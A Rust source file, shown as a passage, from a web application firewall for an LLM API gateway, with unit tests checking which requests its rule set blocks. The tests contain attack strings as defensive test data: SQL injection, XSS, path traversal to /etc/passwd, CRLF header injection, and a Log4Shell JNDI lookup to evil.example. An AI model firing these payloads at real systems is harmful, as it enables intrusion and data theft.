            let msg_start = tx.messages().len();
            let matched_start = tx.matched_rule_ids(0).count();
            let finding_start = tx.findings().len();
            tx.set_response_status(status, head.version);
            for (name, value) in headers {
                tx.add_response_header_bytes(name.as_str().as_bytes(), value.as_bytes())
                    .map_err(|e| e.to_string())?;
            }
            tx.process_response_headers().map_err(|e| e.to_string())?;
            if tx.intervention().is_some() {
                return Ok(self.verdict_since(&tx, msg_start, matched_start, finding_start));
            }
            tx.append_response_body(body).map_err(|e| e.to_string())?;
            tx.process_response_body().map_err(|e| e.to_string())?;
            Ok(self.verdict_since(&tx, msg_start, matched_start, finding_start))
        });
        match result {
            // A response has no one to challenge: a `challenge` rule
            // refuses it.
            Ok(verdict) => verdict.map(|v| Verdict {
                challenge: false,
                ..v
            }),
            // Unlike the request phases, a response the engine could not
            // evaluate is passed: the request was admitted and served, and
            // refusing its response for the engine's failure trades
            // availability for no inspection gained.
            Err(e) => {
                tracing::warn!(error = %e, "WAF could not evaluate a response");
                None
            }
        }
    }

    /// Phases 1 and 2 with the complete request body.
    pub fn check_body(&self, head: &RequestHead<'_>, body: &[u8]) -> Option<Verdict> {
        self.check_body_with(head, body, &[])
    }

    /// [`check_body`](Self::check_body) with a guard's protocol values
    /// ([`check_body_after_with`](Self::check_body_after_with)).
    pub fn check_body_with(
        &self,
        head: &RequestHead<'_>,
        body: &[u8],
        values: &[(String, String)],
    ) -> Option<Verdict> {
        let result = self.transaction(head).and_then(|mut tx| {
            if let Some(v) = self.intervened(&tx) {
                return Ok(Some(v));
            }
            tx.append_request_body(body).map_err(|e| e.to_string())?;
            add_protocol_values(&mut tx, values).map_err(|e| e.to_string())?;
            tx.process_request_body().map_err(|e| e.to_string())?;
            Ok(self.verdict(&tx))
        });
        match result {
            Ok(verdict) => verdict,
            Err(e) => Some(engine_error(&e)),
        }
    }

    /// [`check_body_after`](Self::check_body_after), on the compute pool
    /// ([`crate::compute`]) when `body` is long enough for `offload`, so
    /// that a long inspection does not hold up the other connections of
    /// this core. `Err(Busy)`: the pool refused it and the body was not
    /// inspected.
    pub async fn check_body_after_offloaded(
        self: &Arc<Self>,
        head: &RequestHead<'_>,
        body: &[u8],
        pending: Option<&PendingHead>,
        offload: &crate::compute::Offload,
    ) -> Result<Option<Verdict>, crate::compute::Busy> {
        self.check_body_after_offloaded_with(head, body, pending, offload, None)
            .await
    }

    /// [`check_body_after_offloaded`](Self::check_body_after_offloaded)
    /// with a guard's protocol values
    /// ([`check_body_after_with`](Self::check_body_after_with)), which count
    /// toward the size that decides the offload.
    pub async fn check_body_after_offloaded_with(
        self: &Arc<Self>,
        head: &RequestHead<'_>,
        body: &[u8],
        pending: Option<&PendingHead>,
        offload: &crate::compute::Offload,
        values: Option<&ProtocolValues>,
    ) -> Result<Option<Verdict>, crate::compute::Busy> {
        let size = body.len()
            + values.map_or(0, |v| {
                v.iter().map(|(name, value)| name.len() + value.len()).sum()
            });
        if offload.runs_inline(size) {
            let values = values.map_or(&[][..], |v| &v[..]);
            return Ok(self.check_body_after_with(head, body, pending, values));
        }
        let (waf, owned, copy, pending, values) = (
            Arc::clone(self),
            OwnedHead::of(head),
            bytes::Bytes::copy_from_slice(body),
            pending.cloned(),
            values.cloned(),
        );
        offload
            .run(size, move || {
                let values = values.as_deref().unwrap_or(&[]);
                waf.check_body_after_with(&owned.head(), &copy, pending.as_ref(), values)
            })
            .await
    }

    /// [`check_response`](Self::check_response), on the compute pool when
    /// the request and response bodies together are long enough for
    /// `offload`, as [`check_body_after_offloaded`](Self::check_body_after_offloaded).
    /// `response`: the status, headers and body.
    pub async fn check_response_offloaded(
        self: &Arc<Self>,
        head: &RequestHead<'_>,
        request_body: &[u8],
        response: (u16, &HeaderMap, &[u8]),
        pending: Option<&PendingHead>,
        offload: &crate::compute::Offload,
    ) -> Result<Option<Verdict>, crate::compute::Busy> {
        let (status, headers, body) = response;
        let len = request_body.len() + body.len();
        if offload.runs_inline(len) {
            return Ok(self.check_response(head, request_body, status, headers, body, pending));
        }
        let (waf, head, request_body, headers, body, pending) = (
            Arc::clone(self),
            OwnedHead::of(head),
            bytes::Bytes::copy_from_slice(request_body),
            headers.clone(),
            bytes::Bytes::copy_from_slice(body),
            pending.cloned(),
        );
        offload
            .run(len, move || {
                waf.check_response(
                    &head.head(),
                    &request_body,
                    status,
                    &headers,
                    &body,
                    pending.as_ref(),
                )
            })
            .await
    }
}

/// A [`RequestHead`] owned, to take to the WAF's threads.
pub(crate) struct OwnedHead {
    method: String,
    uri: String,
    version: String,
    headers: HeaderMap,
    authority: Option<String>,
    peer: SocketAddr,
    scope: Option<ScopeKey>,
}

impl OwnedHead {
    pub(crate) fn of(head: &RequestHead<'_>) -> Self {
        Self {
            method: head.method.to_owned(),
            uri: head.uri.to_owned(),
            version: head.version.to_owned(),
            headers: head.headers.clone(),
            authority: head.authority.map(str::to_owned),
            peer: head.peer,
            scope: head.scope.cloned(),
        }
    }

    pub(crate) fn head(&self) -> RequestHead<'_> {
        RequestHead {
            method: &self.method,
            uri: &self.uri,
            version: &self.version,
            headers: &self.headers,
            authority: self.authority.as_deref(),
            peer: self.peer,
            scope: self.scope.as_ref(),
        }
    }
}

#[cfg(test)]
mod tests {
    #[test]
    fn crs_log_data_names_the_variable() {
        assert_eq!(
            super::matched_variable("Matched Data: 1' OR '1'='1 found within ARGS:q: 1' OR '1'='1"),
            Some("ARGS:q".into())
        );
        assert_eq!(
            super::matched_variable(
                "Matched Data: curl found within REQUEST_HEADERS:User-Agent: curl/8"
            ),
            Some("REQUEST_HEADERS:User-Agent".into())
        );
        assert_eq!(super::matched_variable("no variable here"), None);
    }

    use super::*;

    fn repo_root() -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../..")
    }

    /// The LLM gateway's WAF: the CRS with the settings of the LLM API for
    /// every request.
    pub fn test_waf() -> Waf {
        let root = repo_root();
        let llm = crate::security::profiles::WafScope {
            profile: Default::default(),
            llm: Some(String::new()),
            grpc: false,
        };
        let tuning = crate::security::waf_tuning::generate(&[(None, llm)]).unwrap();
        Waf::load(
            &WafConfig {
                crs: Some(root.join("third_party/coreruleset")),
                semantic: false,
                before_crs: Vec::new(),
                rules: vec![],
            },
            1 << 20,
            &tuning,
        )
        .unwrap()
    }

    /// `check --strict` passes what the gateway ships.
    #[test]
    fn the_gateways_own_rules_can_all_match() {
        let config = WafConfig {
            crs: Some(repo_root().join("third_party/coreruleset")),
            semantic: true,
            before_crs: Vec::new(),
            rules: vec![],
        };
        let waf = Waf::load(&config, 1 << 20, "").unwrap();
        assert_eq!(waf.dead_rules(), []);
    }

    /// The operator's rule files come after the CRS and leave the tuning
    /// where it belongs, before CRS's initialization: a tuning that widens
    /// the allowed content types behind the CRS came too late for CRS
    /// 920420's content type policy, and every form POST was refused.
    #[test]
    fn rule_files_after_the_crs_keep_the_tuning_before_it() {
        let root = repo_root();
        let extra = wafi_common::scratch::Scratch::file("after-crs", "conf");
        std::fs::write(
            extra.path(),
            "SecRule ARGS \"@streq never-sent\" \"id:7000001,phase:2,deny,log\"\n",
        )
        .unwrap();
        let config = WafConfig {
            crs: Some(root.join("third_party/coreruleset")),
            semantic: true,
            before_crs: Vec::new(),
            rules: vec![extra.path().to_path_buf()],
        };
        let config = WafConfig {
            before_crs: vec![PathBuf::from("/etc/wafi/waf/pl4.conf")],
            ..config
        };
        let directives = Waf::directives(&config, 1 << 20, "# tuning\n").unwrap();
        let at = |needle: &str| directives.find(needle).unwrap();
        assert!(at("crs-setup.conf.example") < at("# tuning"));
        assert!(at("# tuning") < at("pl4.conf"));
        assert!(at("pl4.conf") < at("REQUEST-901-INITIALIZATION.conf"));
        // How the two decide together: after the operator's settings, so
        // that a threshold they set wins, and before the CRS rules.
        assert!(at("pl4.conf") < at("id:210010"));
        assert!(at("id:210010") < at("REQUEST-901-INITIALIZATION.conf"));
        // The semantic rules count in the CRS's blocking evaluation; what
        // a capability in `detect` would have blocked is recorded after the
        // rules that would have blocked it.
        assert!(at("id:210005") < at("id:210102"));
        assert!(at("id:210102") < at("REQUEST-949-BLOCKING-EVALUATION.conf"));
        assert!(at("REQUEST-949-BLOCKING-EVALUATION.conf") < at("id:210112"));
        assert!(at("id:210112") < at("RESPONSE-950"));
        assert!(at("RESPONSE-959-BLOCKING-EVALUATION.conf") < at("id:210114"));
        assert!(at("id:210114") < at("after-crs"));
        assert!(directives.contains("SecRequestBodyLimit 1048576"));
        let tuning = "SecAction \"id:9000100,phase:1,pass,nolog,t:none,\
            setvar:'tx.allowed_request_content_type=|application/x-www-form-urlencoded| |application/json|'\"\n";
        let config = WafConfig {
            before_crs: Vec::new(),
            ..config
        };
        let tuned = Waf::load(&config, 1 << 20, tuning).unwrap();
        let headers = headers(&[
            ("content-type", "application/x-www-form-urlencoded"),
            ("content-length", "25"),
        ]);
        let verdict = tuned.check_body(
            &head("POST", "/login", &headers),
            b"username=alice&remember=1",
        );
        assert!(verdict.is_none(), "{verdict:?}");
    }

    /// With the semantic rules, each class is decided by the engine that
    /// is precise for it (crs-semantic.conf): injection by the semantic
    /// rules, the CRS's rules for it scoring and logging only; the CRS's
    /// LFI rules and the access policy block alone. A threshold the tuning
    /// sets, removing 210008-210010, or no semantic rules restore blocking
    /// on any CRS rule.
    #[test]
    fn crs_with_semantic_rules_decides_each_class_by_its_engine() {
        let root = repo_root();
        let load = |semantic: bool, tuning: &str| {
            let config = WafConfig {
                crs: Some(root.join("third_party/coreruleset")),
                semantic,
                before_crs: Vec::new(),
                rules: Vec::new(),
            };
            Waf::load(&config, 1 << 20, tuning).unwrap()
        };
        // Forms as well as JSON (the LLM API's settings allow JSON only).
        let forms = "SecAction \"id:9000100,phase:1,pass,nolog,t:none,\
            setvar:'tx.allowed_request_content_type=|multipart/form-data| |application/json|'\"\n";
        let combined = load(true, forms);
        let crs_alone = load(false, forms);
        let threshold = load(
            true,
            &format!(
                "{forms}SecAction \"id:9000101,phase:1,pass,nolog,t:none,\
                 setvar:tx.inbound_anomaly_score_threshold=5\"\n"
            ),
        );
        let removed = load(
            true,
            &format!(
                "{forms}SecAction \"id:9000101,phase:1,pass,nolog,t:none,\
                 ctl:ruleRemoveById=210008-210010\"\n"
            ),
        );
        let h = headers(&[]);
        let blocked = |waf: &Waf, method: &str, uri: &str| -> Option<Vec<String>> {
            waf.check_body(&head(method, uri, &h), b"").map(|v| v.rules)
        };
        let has = |rules: &Option<Vec<String>>, rule: &str| {
            rules
                .as_ref()
                .is_some_and(|r| r.iter().any(|id| id == rule))
        };

        // SQL injection the semantic rules find: refused by them.
        let sqli = "/search?q=1%27%20union%20select%20password%20from%20users--";
        let verdict = blocked(&combined, "GET", sqli);
        assert!(has(&verdict, "210005"), "{verdict:?}");

        // A CRS SQLi rule alone (942100, libinjection on `1--`) and a CRS
        // XSS rule alone (941180, `<!--` in a tracking beacon), which the
        // semantic rules pass: logged, not refused. Without the semantic
        // rules, or with a threshold set or 210008-210010 removed, the
        // CRS refuses them.
        for (uri, rule) in [
            ("/?id=1--", "942100"),
            ("/l?act=PC.lcs&svr=%3C!--cvweb03--%3E", "941180"),
        ] {
            assert_eq!(blocked(&combined, "GET", uri), None, "{uri}");
            let mut tx = combined.transaction(&head("GET", uri, &h)).unwrap();
            tx.append_request_body(b"").unwrap();
            let _ = tx.process_request_body();
            assert!(tx.intervention().is_none(), "{uri}");
            assert!(
                tx.matched_rules().iter().any(|id| id == rule),
                "{uri}: {:?}",
                tx.matched_rules()
            );
            for waf in [&crs_alone, &threshold, &removed] {
                let verdict = blocked(waf, "GET", uri);
                assert!(has(&verdict, rule), "{uri}: {verdict:?}");
            }
        }

        // The CRS's LFI rules (930130, a restricted file), its header
        // injection in a query parameter (921160) and the access policy
        // (911100, a method the settings do not allow) block alone.
        for (method, uri, rule) in [
            ("GET", "/.git/", "930130"),
            ("GET", "/logout?to=%0d%0aSet-Cookie:%20a=1", "921160"),
            ("PUT", "/", "911100"),
        ] {
            for waf in [&combined, &crs_alone] {
                let verdict = blocked(waf, method, uri);
                assert!(has(&verdict, rule), "{method} {uri}: {verdict:?}");
            }
        }

        // A multipart form passes: the CRS's part counters (922140-922160)
        // match every multipart body and do not block.
        let body = b"--b0undary\r\nContent-Disposition: form-data; name=\"name\"\r\n\r\nalice\r\n--b0undary--\r\n";
        let len = body.len().to_string();
        let form = headers(&[
            ("content-type", "multipart/form-data; boundary=b0undary"),
            ("content-length", &len),
        ]);
        let verdict = combined.check_body(&head("POST", "/profile", &form), body);
        assert!(verdict.is_none(), "{verdict:?}");
        assert!(blocked(&combined, "GET", "/?q=hello+world").is_none());
    }

    /// The rules crs-semantic.conf lets block alone are detections that
    /// score: a CRS rule in its ids that does not score (a counter, a
    /// setting) would refuse every request it matches. Checked against the
    /// CRS files, so that a CRS update that adds such a rule fails here.
    #[test]
    fn crs_rules_that_block_alone_all_score() {
        let root = repo_root();
        let text = builtin::CRS_SEMANTIC;
        let start = text.find("SecRuleUpdateActionById").unwrap();
        let line: String = text[start..]
            .lines()
            .take_while(|l| !l.trim_start().starts_with('"'))
            .collect::<Vec<_>>()
            .join(" ");
        let ranges: Vec<(u32, u32)> = line
            .split_whitespace()
            .skip(1)
            .filter(|w| *w != "\\")
            .map(|w| match w.split_once('-') {
                Some((a, b)) => (a.parse().unwrap(), b.parse().unwrap()),
                None => (w.parse().unwrap(), w.parse().unwrap()),
            })
            .collect();
        assert!(ranges.len() > 5, "{ranges:?}");
        let mut checked = 0;
        for entry in std::fs::read_dir(root.join("third_party/coreruleset/rules")).unwrap() {
            let path = entry.unwrap().path();
            if path.extension().is_none_or(|e| e != "conf") {
                continue;
            }
            let rules = std::fs::read_to_string(&path).unwrap();
            // A rule, with its chain, runs from one unindented SecRule or
            // SecAction to the next.
            let starts: Vec<usize> = rules
                .match_indices("\nSecRule ")
                .chain(rules.match_indices("\nSecAction"))
                .map(|(i, _)| i)
                .collect::<std::collections::BTreeSet<_>>()
                .into_iter()
                .collect();
            for (n, &at) in starts.iter().enumerate() {
                let rule = &rules[at..starts.get(n + 1).copied().unwrap_or(rules.len())];
                let Some(id) = rule
                    .split("id:")
                    .nth(1)
                    .and_then(|r| r.split(|c: char| !c.is_ascii_digit()).next())
                    .and_then(|d| d.parse::<u32>().ok())
                else {
                    continue;
                };
                if ranges.iter().any(|&(a, b)| (a..=b).contains(&id)) {
                    checked += 1;
                    assert!(
                        rule.contains("inbound_anomaly_score_pl"),
                        "CRS rule {id} blocks alone (crs-semantic.conf) but does not score"
                    );
                }
            }
        }
        assert!(checked > 30, "{checked}");
    }

    /// A scope's settings are an engine preset, chosen by the scope the
    /// router resolved for the request: its rules stand before CRS's
    /// initialization, where crs-setup's settings are, and that
    /// initialization stays prepared for every preset and for requests of
    /// none (a rule matching the Host header there made every request run
    /// ~55 setup rules again). It acts on its scopes alone: one scope's
    /// methods allow PUT, which CRS's defaults refuse elsewhere; requests
    /// no site takes run at paranoia level 2. The Host header plays no
    /// part, and a route the tuning does not name takes its site's.
    #[test]
    fn scope_presets_keep_crs_initialization_prepared() {
        let root = repo_root();
        let config = WafConfig {
            crs: Some(root.join("third_party/coreruleset")),
            semantic: false,
            before_crs: Vec::new(),
            rules: Vec::new(),
        };
        let tuning = "SecAction \"id:9000100,phase:1,pass,nolog,t:none,tag:'wafi-preset/put',\
            setvar:'tx.allowed_methods=|GET| |HEAD| |POST| |OPTIONS| |PUT|'\"\n\
            SecRule REQUEST_FILENAME \"!@contains ;\" \"id:9000101,phase:1,pass,nolog,t:none,\
            tag:'wafi-preset/put',chain,ctl:ruleRemoveTargetById=942100;ARGS:q\"\n\
            \x20 SecRule REQUEST_FILENAME \"@rx ^/search(?:/|$)\" \"t:none,t:normalizePathWin\"\n\
            SecAction \"id:9000102,phase:1,pass,nolog,t:none,tag:'wafi-preset/strict',\
            setvar:tx.blocking_paranoia_level=2,setvar:tx.detection_paranoia_level=2,\
            ctl:ruleRemoveById=920350\"\n\
            # wafi-preset put scope put\n\
            # wafi-preset - scope plain\n\
            # wafi-preset - scope put /plain/\n\
            # wafi-preset strict default\n";
        let plain = Waf::load(&config, 1 << 20, "").unwrap();
        let tuned = Waf::load(&config, 1 << 20, tuning).unwrap();
        let base = plain.engine.prepared_rule_count();
        assert!(base > 20, "{base}");
        assert_eq!(tuned.engine.prepared_rule_count(), base);
        let put = tuned.engine.preset("put");
        let strict = tuned.engine.preset("strict");
        assert!(put.is_some() && strict.is_some() && put != strict);
        assert_eq!(tuned.engine.prepared_rule_count_for(put), base + 1);
        assert_eq!(tuned.engine.prepared_rule_count_for(strict), base + 1);

        let put_scope = ScopeKey::site("put");
        let put_route = ScopeKey::route("put", "/api/");
        let put_plain = ScopeKey::route("put", "/plain/");
        let plain_scope = ScopeKey::site("plain");
        let other = ScopeKey::site("other");
        for host in ["put.example", "plain.example", "other.example"] {
            let mut h = headers(&[]);
            h.insert("host", host.parse().unwrap());
            let at = |scope: Option<&ScopeKey>| {
                let mut head = head("GET", "/", &h);
                head.scope = scope;
                tuned.preset(&head)
            };
            assert_eq!(at(Some(&put_scope)), put);
            assert_eq!(at(Some(&put_route)), put, "a route takes its site's");
            assert_eq!(at(Some(&put_plain)), None, "unless it has its own");
            assert_eq!(at(Some(&plain_scope)), None);
            assert_eq!(at(Some(&other)), strict, "a scope no line names");
            assert_eq!(at(None), strict);
        }
        let check = |method: &str, scope: Option<&ScopeKey>| {
            let h = headers(&[]);
            let mut head = head(method, "/", &h);
            head.scope = scope;
            tuned.check_body(&head, b"").is_some()
        };
        assert!(!check("PUT", Some(&put_scope)));
        assert!(!check("PUT", Some(&put_route)));
        assert!(check("PUT", Some(&plain_scope)));
        assert!(check("PUT", None));
        // Paranoia level 2 where the default preset runs only.
        let level = |scope: Option<&ScopeKey>| {
            let h = headers(&[]);
            let mut head = head("GET", "/", &h);
            head.scope = scope;
            let tx = tuned.transaction(&head).unwrap();
            tx.tx()
                .iter()
                .find(|(key, _)| *key == "detection_paranoia_level")
                .map(|(_, value)| value.to_string())
        };
        assert_eq!(level(None).as_deref(), Some("2"));
        assert_eq!(level(Some(&put_scope)).as_deref(), Some("1"));
        assert_eq!(level(Some(&plain_scope)).as_deref(), Some("1"));
        // A transaction kept from phase 1 under one scope is not gone on
        // with under another.
        let h = headers(&[]);
        let mut first = head("PUT", "/", &h);
        first.scope = Some(&put_scope);
        let (_, pending) = tuned.check_head_keeping(&first);
        let mut second = head("PUT", "/", &h);
        second.scope = Some(&plain_scope);
        assert!(
            tuned
                .check_body_after(&second, b"", Some(&pending))
                .is_some()
        );
    }

    fn head<'a>(method: &'a str, uri: &'a str, headers: &'a HeaderMap) -> RequestHead<'a> {
        RequestHead {
            method,
            uri,
            version: "HTTP/1.1",
            headers,
            authority: None,
            peer: "203.0.113.7:5000".parse().unwrap(),
            scope: None,
        }
    }

    fn headers(pairs: &[(&'static str, &str)]) -> HeaderMap {
        let mut h = HeaderMap::new();
        h.insert("host", "wafi.example".parse().unwrap());
        h.insert("accept", "*/*".parse().unwrap());
        h.insert("user-agent", "OpenAI/Python 1.99".parse().unwrap());
        for (k, v) in pairs {
            h.insert(*k, v.parse().unwrap());
        }
        h
    }

    #[test]
    fn prompts_with_code_are_allowed() {
        let waf = test_waf();
        let h = headers(&[("content-type", "application/json")]);
        let body = br#"{"model":"m","messages":[{"role":"user","content":"Fix: SELECT * FROM users WHERE id=1 OR 1=1; <script>alert(1)</script>; cat /etc/passwd; ${jndi:ldap://x}"}]}"#;
        assert_eq!(
            waf.check_body(&head("POST", "/v1/chat/completions", &h), body),
            None
        );
        assert_eq!(
            waf.check_head(&head("GET", "/v1/models", &headers(&[]))),
            None
        );
        // Texts to embed, and token ids, are model input too
        let ids: Vec<String> = (0..8191)
            .map(|i| (i * 7919 % 100_000).to_string())
            .collect();
        for (path, body) in [
            (
                "/v1/embeddings",
                br#"{"model":"e","input":["SELECT * FROM users WHERE id=1 OR 1=1; cat /etc/passwd"]}"#.to_vec(),
            ),
            (
                "/openai/deployments/emb/embeddings",
                format!(r#"{{"input":[[{}]]}}"#, ids.join(",")).into_bytes(),
            ),
        ] {
            assert_eq!(waf.check_body(&head("POST", path, &h), &body), None, "{path}");
        }
    }

    #[test]
    fn attacks_in_headers_and_uri_are_blocked() {
        let waf = test_waf();
        let cases = [
            (
                "GET",
                "/v1/models?id=1%27%20OR%20%271%27=%271",
                headers(&[]),
            ),
            ("GET", "/v1/models/../../etc/passwd", headers(&[])),
            (
                "GET",
                "/v1/models",
                headers(&[("user-agent", "${jndi:ldap://evil.example/a}")]),
            ),
            (
                "GET",
                "/v1/models",
                headers(&[("user-agent", "sqlmap/1.7")]),
            ),
            (
                "GET",
                "/v1/models",
                headers(&[("referer", "<script>alert(1)</script>")]),
            ),
            ("PUT", "/v1/models", headers(&[])),
        ];
        for (method, uri, h) in &cases {
            let verdict = waf.check_body(&head(method, uri, h), b"");
            assert!(verdict.is_some(), "not blocked: {method} {uri} {h:?}");
        }
    }

    #[test]
    fn http2_authority_stands_in_for_the_host_header() {
        let waf = test_waf();
        let mut h = headers(&[]);
        h.remove("host");
        let mut h2 = head("GET", "/v1/models", &h);
        h2.version = "HTTP/2.0";
        assert!(
            waf.check_body(&h2, b"").is_some(),
            "no Host at all is still suspicious"
        );
        h2.authority = Some("wafi.example");
        assert_eq!(waf.check_body(&h2, b""), None);
    }

    #[test]
    fn phase_one_rules_block_before_the_body_arrives() {
        let waf = test_waf();
        let scanner = headers(&[
            ("user-agent", "sqlmap/1.7"),
            ("content-type", "application/json"),
        ]);
        assert!(
            waf.check_head(&head("POST", "/v1/chat/completions", &scanner))
                .is_some()
        );
        let form = headers(&[("content-type", "application/x-www-form-urlencoded")]);
        assert!(
            waf.check_head(&head("POST", "/v1/chat/completions", &form))
                .is_some()
        );
        // Phase-2 header rules still apply once the body is evaluated.
        let jndi = headers(&[
            ("user-agent", "${jndi:ldap://evil.example/a}"),
            ("content-type", "application/json"),
        ]);
        let body = br#"{"model":"m","messages":[{"role":"user","content":"hi"}]}"#;
        assert!(
            waf.check_body(&head("POST", "/v1/chat/completions", &jndi), body)
                .is_some()
        );
    }

    #[test]
    fn injection_in_json_outside_prompts_is_blocked() {
        let waf = test_waf();
        let h = headers(&[("content-type", "application/json")]);
        let verdict = waf.check_body(
            &head("POST", "/v1/other", &h),
            br#"{"q":"1' UNION SELECT password FROM users--"}"#,
        );
        let verdict = verdict.expect("blocked");
        assert!(
            verdict.rules.iter().any(|r| r.starts_with("942")),
            "{verdict:?}"
        );
    }

    /// The body phase gone on from a kept phase 1, and evaluating the head
    /// again, as before phase 1 was kept.
    /// A body inspected on the WAF's threads gets the verdict it gets inline,
    /// kept head or not, request or response, and never on the caller's
    /// thread.
    #[tokio::test(flavor = "current_thread")]
    async fn offloaded_inspections_judge_as_inline_ones() {
        let waf = Arc::new(test_waf());
        let h = headers(&[("content-type", "application/json")]);
        let attack = format!(
            r#"{{"pad":"{}","q":"1' UNION SELECT password FROM users--"}}"#,
            "a".repeat(20_000)
        );
        let clean = format!(r#"{{"pad":"{}","q":"blue shoes"}}"#, "a".repeat(20_000));
        let compute = crate::compute::Compute::global(&crate::config::Edge::default());
        let pool = crate::compute::Offload::new(&compute.waf, 1, 0);
        for body in [attack.as_bytes(), clean.as_bytes()] {
            let head = head("POST", "/v1/other", &h);
            let inline = waf.check_body(&head, body);
            let offloaded = waf
                .check_body_after_offloaded(&head, body, None, &pool)
                .await
                .unwrap();
            assert_eq!(offloaded, inline);
            let (_, pending) = waf.check_head_keeping(&head);
            let kept = waf
                .check_body_after_offloaded(&head, body, Some(&pending), &pool)
                .await
                .unwrap();
            assert_eq!(kept, inline);
            let response_inline = waf.check_response(&head, body, 200, &h, b"{}", None);
            let response = waf
                .check_response_offloaded(&head, body, (200, &h, b"{}"), None, &pool)
                .await
                .unwrap();
            assert_eq!(response, response_inline);
        }
        assert!(
            waf.check_body(&head("POST", "/v1/other", &h), attack.as_bytes())
                .is_some()
        );
    }

    fn kept_and_replayed(
        waf: &Waf,
        head: &RequestHead<'_>,
        body: &[u8],
    ) -> (Option<Verdict>, Option<Verdict>, Option<Verdict>) {
        let (first, pending) = waf.check_head_keeping(head);
        let kept = waf.check_body_after(head, body, Some(&pending));
        // Past its body phase: a second body phase cannot go on from it.
        assert!(
            pending
                .0
                .lock()
                .unwrap()
                .as_ref()
                .is_none_or(|(_, _, body_done)| *body_done)
        );
        (first, kept, waf.check_body(head, body))
    }

    #[test]
    fn a_kept_head_scores_on_into_the_body_as_a_replay_does() {
        let waf = test_waf();
        let h = headers(&[("content-type", "application/json")]);
        let head = head("POST", "/v1/other", &h);
        // Phase 1 alone passes; the body's injection takes the score over the
        // threshold.
        let body = br#"{"q":"1' UNION SELECT password FROM users--"}"#;
        let (first, kept, replayed) = kept_and_replayed(&waf, &head, body);
        assert_eq!(first, None);
        assert!(kept.is_some(), "the body must be blocked");
        assert_eq!(kept, replayed);
        // And a clean body passes either way.
        let (_, kept, replayed) = kept_and_replayed(&waf, &head, br#"{"q":"books"}"#);
        assert_eq!((kept.clone(), replayed), (None, None));
    }

    #[test]
    fn a_phase_one_rule_removal_carries_into_the_body_phase() {
        let rules = wafi_common::scratch::Scratch::file("wafi-kept-head", "conf");
        std::fs::write(
            &rules,
            "SecRuleEngine On\nSecRequestBodyAccess On\n\
             SecRule REQUEST_HEADERS:X-Skip \"@streq 1\" \"id:1,phase:1,pass,nolog,ctl:ruleRemoveById=3\"\n\
             SecRule ARGS:q \"@contains bad\" \"id:3,phase:2,deny,status:403,msg:'bad'\"\n",
        )
        .unwrap();
        let waf = Waf::load(&WafConfig::bare(vec![rules.to_path_buf()]), 1 << 20, "").unwrap();
        std::fs::remove_file(&rules).unwrap();
        let form = ("content-type", "application/x-www-form-urlencoded");
        for (skip, blocked) in [(true, false), (false, true)] {
            let h = if skip {
                headers(&[form, ("x-skip", "1")])
            } else {
                headers(&[form])
            };
            let head = head("POST", "/submit", &h);
            let (first, kept, replayed) = kept_and_replayed(&waf, &head, b"q=bad");
            assert_eq!(first, None);
            assert_eq!(kept.is_some(), blocked, "x-skip {skip}");
            assert_eq!(kept, replayed);
        }
    }

    /// A search the backtracking matcher gives up on refuses the request, in
    /// either request phase and after the operator's own rules.
    #[test]
    fn a_pattern_past_its_step_limit_refuses_the_request() {
        let rules = wafi_common::scratch::Scratch::file("wafi-pcre-limit", "conf");
        std::fs::write(
            &rules,
            "SecPcreMatchLimit 1000\n\
             SecRule REQUEST_HEADERS:X-Probe \"@rx (?<!x)attack\" \"id:1,phase:1,deny,status:403\"\n\
             SecRule ARGS:q \"@rx (?<!x)attack\" \"id:2,phase:2,deny,status:403\"\n",
        )
        .unwrap();
        let waf = Waf::load(&WafConfig::bare(vec![rules.to_path_buf()]), 1 << 20, "").unwrap();
        let form = headers(&[("content-type", "application/x-www-form-urlencoded")]);
        let post = head("POST", "/submit", &form);
        let refused = |v: Option<Verdict>| v.map(|v| (v.status, v.rules, v.detect_only));
        assert_eq!(waf.check_body(&post, b"q=xattack"), None);
        let long = format!("q={}attack", "a".repeat(5000));
        assert_eq!(
            refused(waf.check_body(&post, long.as_bytes())),
            Some((400, vec!["200005".to_string()], false))
        );
        let probe = format!("{}attack", "a".repeat(5000));
        let mut h = headers(&[]);
        h.insert("x-probe", probe.parse().unwrap());
        assert_eq!(
            refused(waf.check_head(&head("GET", "/", &h))),
            Some((400, vec!["200015".to_string()], false))
        );
    }

    #[test]
    fn a_head_changed_after_phase_one_is_evaluated_again() {
        let waf = test_waf();
        let h = headers(&[("content-type", "application/json")]);
        let (_, pending) = waf.check_head_keeping(&head("POST", "/v1/other", &h));
        // A later step added a header the rules react to.
        let changed = headers(&[
            ("content-type", "application/json"),
            ("x-forwarded-host", "${jndi:ldap://x}"),
        ]);
        let head = head("POST", "/v1/other", &changed);
        let kept = waf.check_body_after(&head, b"{}", Some(&pending));
        assert_eq!(kept, waf.check_body(&head, b"{}"));
    }

    #[test]
    fn check_response_runs_phase3_and_phase4_after_inbound_hit() {
        let rules = wafi_common::scratch::Scratch::file("wafi-p14-resp", "conf");
        std::fs::write(
            &rules,
            "SecRuleEngine On\n\
             SecRequestBodyAccess On\n\
             SecResponseBodyAccess On\n\
             SecResponseBodyMimeType text/plain text/html application/json\n\
             SecRule ARGS:q \"@contains attack\" \"id:942100,phase:2,deny,status:403,severity:'CRITICAL',msg:'inbound hit'\"\n\
             SecRule RESPONSE_BODY \"@contains SECRET_STACK_TRACE\" \"id:951100,phase:4,deny,status:500,severity:'CRITICAL',msg:'outbound leak'\"\n",
        )
        .unwrap();
        let waf = Waf::load(&WafConfig::bare(vec![rules.to_path_buf()]), 1 << 20, "").unwrap();
        std::fs::remove_file(&rules).unwrap();

        let req_h = headers(&[("content-type", "application/x-www-form-urlencoded")]);
        let req_head = head("POST", "/submit", &req_h);
        let resp_h = headers(&[("content-type", "text/plain")]);

        // Even when the inbound request triggered a Phase 2 deny (e.g. Detect
        // mode let the request reach upstream), check_response must clear the
        // inbound replay intervention, evaluate Phase 3/4, and report ONLY the
        // outbound finding.
        let v = waf
            .check_response(
                &req_head,
                b"q=attack",
                200,
                &resp_h,
                b"oops SECRET_STACK_TRACE",
                None,
            )
            .expect("Phase 4 outbound rule must trigger");
        assert_eq!(v.status, 500);
        assert_eq!(v.rules, vec!["951100"]);

        // And a clean response must return None (NOT re-report the inbound rule 1001).
        assert_eq!(
            waf.check_response(&req_head, b"q=attack", 200, &resp_h, b"all good", None),
            None
        );
    }

    #[test]
    fn a_kept_transaction_judges_the_response_as_a_replay_does() {
        // Rules in every phase, and a score set in phase 2 that a phase 4
        // rule reads: going on with the request's transaction must give what
        // replaying the request does.
